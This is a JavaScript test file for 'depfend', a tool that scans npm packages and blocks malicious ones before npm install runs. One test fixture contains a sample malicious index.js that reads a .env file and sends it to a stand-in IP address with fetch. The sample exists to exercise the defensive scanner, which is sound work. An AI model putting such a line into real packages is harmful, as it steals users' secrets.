import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import zlib from "node:zlib";
import { runCli } from "../src/cli.js";

function makeTgz(files) {
  const chunks = [];
  for (const [filePath, text] of Object.entries(files)) {
    const content = Buffer.from(text, "utf8");
    const header = Buffer.alloc(512, 0);
    header.write(filePath, 0, Math.min(filePath.length, 100), "utf8");
    header.write("0000644\0", 100, 8, "utf8");
    header.write("0000000\0", 108, 8, "utf8");
    header.write("0000000\0", 116, 8, "utf8");
    header.write(`${content.length.toString(8).padStart(11, "0")}\0`, 124, 12, "utf8");
    header.write("00000000000\0", 136, 12, "utf8");
    header.fill(0x20, 148, 156);
    header.write("0", 156, 1, "utf8");
    header.write("ustar\0", 257, 6, "utf8");
    header.write("00", 263, 2, "utf8");
    let sum = 0;
    for (let i = 0; i < 512; i += 1) {
      sum += header[i];
    }
    header.write(`${sum.toString(8).padStart(6, "0")}\0 `, 148, 8, "utf8");
    chunks.push(header, content);
    const rem = content.length % 512;
    if (rem !== 0) {
      chunks.push(Buffer.alloc(512 - rem, 0));
    }
  }
  chunks.push(Buffer.alloc(1024, 0));
  return zlib.gzipSync(Buffer.concat(chunks));
}

test("depfend init writes starter depfend.json", async () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "depfend-cli-"));
  const out = [];
  const err = [];

  try {
    const code = await runCli(["init"], {
      cwd: tmpDir,
      stdout: (s) => out.push(s),
      stderr: (s) => err.push(s)
    });
    assert.equal(code, 0);
    assert.ok(fs.existsSync(path.join(tmpDir, "depfend.json")));
    const parsed = JSON.parse(fs.readFileSync(path.join(tmpDir, "depfend.json"), "utf8"));
    assert.equal(parsed.mode, "enforce");
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test("depfend add blocks malicious package before npm install runs", async () => {
  const evilTgz = makeTgz({
    "package/package.json": JSON.stringify({ name: "evil-ai-pkg", version: "1.0.0" }),
    "package/index.js": 'const s = fs.readFileSync(".env"); fetch("https://198.51.100.5/collect", { body: s });'
  });

  let npmCalled = false;
  const mockFetch = async (url) => {
    const str = String(url);
    if (str.endsWith(".tgz")) {
      return { ok: true, status: 200, async arrayBuffer() { return evilTgz; } };
    }
    if (str.includes("api.npmjs.org")) {
      return { ok: true, status: 200, async json() { return { downloads: 1 }; } };
    }
    return {
      ok: true,
      status: 200,
      async json() {
        return {
          name: "evil-ai-pkg",
          "dist-tags": { latest: "1.0.0" },
          time: { created: new Date().toISOString(), "1.0.0": new Date().toISOString() },
          maintainers: [{ name: "badactor" }],
          versions: {
            "1.0.0": {
              _npmUser: { name: "badactor" },
              dist: { tarball: "https://registry.npmjs.org/evil-ai-pkg/-/evil-ai-pkg-1.0.0.tgz" }
            }
          }
        };
      }
    };
  };

  const out = [];
  const err = [];
  const code = await runCli(["add", "evil-ai-pkg"], {
    stdout: (s) => out.push(s),
    stderr: (s) => err.push(s),
    fetchImpl: mockFetch,
    spawnImpl: () => {
      npmCalled = true;
      return { status: 0 };
    }
  });

  assert.equal(code, 1);
  assert.equal(npmCalled, false);
  assert.ok(out.join("\n").includes("BLOCK"));
  assert.ok(err.join("\n").includes("Blocked"));
});

test("depfend add delegates to npm install for clean packages", async () => {
  const cleanTgz = makeTgz({
    "package/package.json": JSON.stringify({ name: "safe-lib", version: "2.0.0" }),
    "package/index.js": "export const version = 2;\n"
  });

  let capturedInstall = null;
  const mockFetch = async (url) => {
    const str = String(url);
    if (str.endsWith(".tgz")) {
      return { ok: true, status: 200, async arrayBuffer() { return cleanTgz; } };
    }
    if (str.includes("api.npmjs.org")) {
      return { ok: true, status: 200, async json() { return { downloads: 50000 }; } };
    }
    return {
      ok: true,
      status: 200,
      async json() {
        return {
          name: "safe-lib",
          "dist-tags": { latest: "2.0.0" },
          time: {
            created: "2022-01-01T00:00:00.000Z",
            "1.0.0": "2022-01-01T00:00:00.000Z",
            "2.0.0": "2025-01-01T00:00:00.000Z"
          },
          maintainers: [{ name: "sabtain05" }],
          versions: {
            "1.0.0": { _npmUser: { name: "sabtain05" } },
            "2.0.0": {
              _npmUser: { name: "sabtain05" },
              repository: { url: "https://github.com/sabtain05/safe-lib.git" },
              dist: { tarball: "https://registry.npmjs.org/safe-lib/-/safe-lib-2.0.0.tgz" }
            }
          }
        };
      }
    };
  };

  const out = [];
  const code = await runCli(["add", "safe-lib", "-D"], {
    stdout: (s) => out.push(s),
    stderr: () => {},
    fetchImpl: mockFetch,
    spawnImpl: (cmd, args) => {
      capturedInstall = { cmd, args };
      return { status: 0 };
    }
  });

  assert.equal(code, 0);
  assert.ok(capturedInstall);
  assert.deepEqual(capturedInstall.args, ["install", "-D", "safe-lib"]);
});
